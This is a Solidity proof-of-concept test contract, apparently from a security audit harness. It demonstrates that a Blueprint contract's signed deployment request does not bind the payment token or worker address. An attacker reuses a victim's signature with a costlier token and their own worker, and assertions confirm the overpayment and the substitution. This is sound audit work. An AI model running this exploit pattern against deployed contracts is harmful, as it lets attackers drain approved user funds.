// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "./MockERC20.sol";

contract Exploit_225_L06_r1 is ExhibitHarness {
    MockERC20 internal tokenB;
    address internal victim;
    address internal attacker;
    address internal attackerWorker;
    bytes32 internal pid;
    string internal proposal = "base64Proposal";
    string internal serverURL = "app.crestal.network";

    function _setup() private {
        uint256 pk = 0xA11CE;
        victim = vm.addr(pk);
        attacker = address(0xCAFE);
        attackerWorker = address(0xDEAD);
        pid = keccak256("project-l06");

        tokenB = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(tokenB), 1000e18);

        mockToken.mint(victim, 1000e18);
        tokenB.mint(victim, 2000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = tokenB.balanceOf(victim);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid,
            proposal,
            attackerWorker,
            serverURL,
            address(tokenB),
            sig
        );

        uint256 afterBal = tokenB.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim did not overpay via substituted token");

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attackerWorker, "private worker was not substituted");
    }
}
